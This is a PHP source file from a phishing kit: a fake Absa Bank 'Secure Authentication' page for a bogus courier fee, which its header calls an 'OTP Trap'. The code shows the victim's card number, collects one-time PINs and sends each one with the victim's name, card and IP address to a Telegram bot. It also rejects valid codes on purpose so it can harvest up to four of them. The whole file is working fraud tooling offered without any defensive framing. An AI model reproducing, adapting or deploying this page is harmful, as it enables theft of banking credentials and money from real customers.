<?php
/**
 * absa.php - [Step 4: Absa App/OTP Trap]
 * Coded by: L'Bichir (V8 Edition)
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$price = $val_fee ?? "R 22.50";
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';
$card_display = substr($card_num, 0, 4) . ' **** **** ' . substr($card_num, -4);
$date = date("d M, Y");

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png";
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log Hit l' Telegram
    $msg = "🏦 **ABSA BANK HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "🔢 Card: `".$card_display."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Redirect to donee.php
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "Invalid verification code. Please check your SMS and try again.";
    }
}
?>

<style>
    .absa-card {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); overflow: hidden;
        max-width: 500px; margin: 0 auto;
    }
    
    .absa-header { padding: 20px; text-align: center; border-bottom: 1px solid #f5f5f5; display: flex; justify-content: space-between; align-items: center; }
    .absa-header img.bank-logo { height: 35px; }
    .absa-header img.net-logo { height: 30px; }

    .absa-body { padding: 30px; text-align: center; }

    .absa-title { font-size: 18px; color: #333; font-weight: 700; margin-bottom: 25px; }

    /* Timer Ring */
    .circle-timer { position: relative; width: 90px; height: 90px; margin: 0 auto 25px; }
    .circle-bg { fill: none; stroke: #f0f0f0; stroke-width: 5; }
    .circle-progress { fill: none; stroke: #be0028; stroke-width: 5; stroke-dasharray: 251; stroke-dashoffset: 0; transition: 1s linear; transform: rotate(-90deg); transform-origin: center; }
    .timer-value { position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); font-size: 18px; font-weight: 800; color: #be0028; }

    .msg-box { min-height: 60px; margin-bottom: 20px; font-size: 14px; color: #444; line-height: 1.5; }

    .absa-details { width: 100%; font-size: 13px; margin-bottom: 25px; border-collapse: collapse; border-top: 1px solid #f0f0f0; }
    .absa-details td { padding: 10px 0; border-bottom: 1px solid #fafafa; }
    .absa-details td:first-child { color: #888; text-align: left; }
    .absa-details td:last-child { font-weight: 700; color: #333; text-align: right; }
    
    .absa-input {
        width: 100%; padding: 15px; border: 1px solid #ccc; border-radius: 6px;
        text-align: center; font-size: 24px; letter-spacing: 8px;
        margin-bottom: 20px; background: #fff; font-family: monospace; font-weight: bold;
    }
    .absa-input:focus { border-color: #be0028; outline: none; box-shadow: 0 0 0 4px rgba(190, 0, 40, 0.05); }

    .absa-btn {
        background-color: #be0028; color: white; border: none; width: 100%;
        padding: 16px; border-radius: 6px; font-size: 16px; font-weight: 700; cursor: pointer;
        text-transform: uppercase; transition: 0.3s;
    }
    .absa-btn:hover { background-color: #90001e; }

    .err-msg { color: #be0028; font-size: 13px; margin-bottom: 15px; font-weight: 700; background: #fff0f1; padding: 10px; border-radius: 5px; border: 1px solid #ffd1d5; }
    
    .fade-in { animation: fadeIn 0.5s ease-in; }
    @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
</style>

<div class="absa-card">
    <div class="absa-header">
        <img src="https://thevault.co.zw/wpp/png/absa.png" class="bank-logo" alt="Absa">
        <img src="<?php echo $network_logo; ?>" class="net-logo" alt="Network">
    </div>

    <div class="absa-body">
        <div class="absa-title">Secure Authentication</div>

        <!-- THE RING -->
        <div class="circle-timer">
            <svg width="90" height="90">
                <circle class="circle-bg" cx="45" cy="45" r="40"></circle>
                <circle id="absaRing" class="circle-progress" cx="45" cy="45" r="40"></circle>
            </svg>
            <div class="timer-value" id="absaTime">02:00</div>
        </div>

        <div class="msg-box">
            <div id="msg-app">
                <i class="fa-solid fa-bell fa-shake" style="color:#be0028; font-size:20px; margin-bottom:10px;"></i><br>
                A SureCheck notification has been sent to your device. Please authorize the transaction in your Absa app.
            </div>
            <div id="msg-otp" style="display:none;" class="fade-in">
                <strong>Action Required:</strong><br>
                Please enter the One Time PIN (OTP) sent to your mobile phone.
            </div>
        </div>

        <table class="absa-details">
            <tr><td>Merchant:</td><td>The Courier Guy (ZA)</td></tr>
            <tr><td>Amount:</td><td><?php echo $val_fee; ?></td></tr>
            <tr><td>Card:</td><td><?php echo $card_display; ?></td></tr>
        </table>

        <!-- FORM -->
        <form method="POST" id="otpForm" style="display:none;" class="fade-in">
            <input type="tel" name="otp_code" class="absa-input" placeholder="••••••" maxlength="8" required autofocus>
            
            <?php if($otp_error): ?>
                <div class="err-msg"><i class="fa-solid fa-circle-exclamation"></i> <?php echo $otp_error; ?></div>
            <?php endif; ?>

            <button type="submit" class="absa-btn">Verify Payment</button>
            <p style="margin-top:20px;"><a href="#" style="color:#555; font-size:12px; font-weight:700; text-decoration:none;">Resend Code</a></p>
        </form>
    </div>
</div>

<script>
    // --- TIMER & SWITCH LOGIC ---
    let totalTime = 120; // 2 Minutes
    let switchAt = 110;  // Switch after 10 seconds
    let timeLeft = totalTime;
    let ring = document.getElementById('absaRing');
    let text = document.getElementById('absaTime');
    let circ = 251; // 2 * PI * R

    // If PHP Error, show OTP immediately
    let isError = <?php echo $otp_error ? 'true' : 'false'; ?>;
    if(isError) {
        document.getElementById('msg-app').style.display = 'none';
        document.getElementById('msg-otp').style.display = 'block';
        document.getElementById('otpForm').style.display = 'block';
        timeLeft = 0;
        ring.style.strokeDashoffset = circ;
        text.innerText = "00:00";
    }

    let interval = setInterval(() => {
        if(timeLeft <= 0 || isError) return;
        timeLeft--;

        let m = Math.floor(timeLeft / 60);
        let s = timeLeft % 60;
        text.innerText = "0" + m + ":" + (s < 10 ? "0"+s : s);
        
        let offset = circ - (timeLeft / totalTime) * circ;
        ring.style.strokeDashoffset = offset;

        // Switch to OTP Input
        if((totalTime - timeLeft) >= 10) {
            document.getElementById('msg-app').style.display = 'none';
            document.getElementById('msg-otp').style.display = 'block';
            document.getElementById('otpForm').style.display = 'block';
        }

        if(timeLeft <= 0) clearInterval(interval);
    }, 1000);
</script>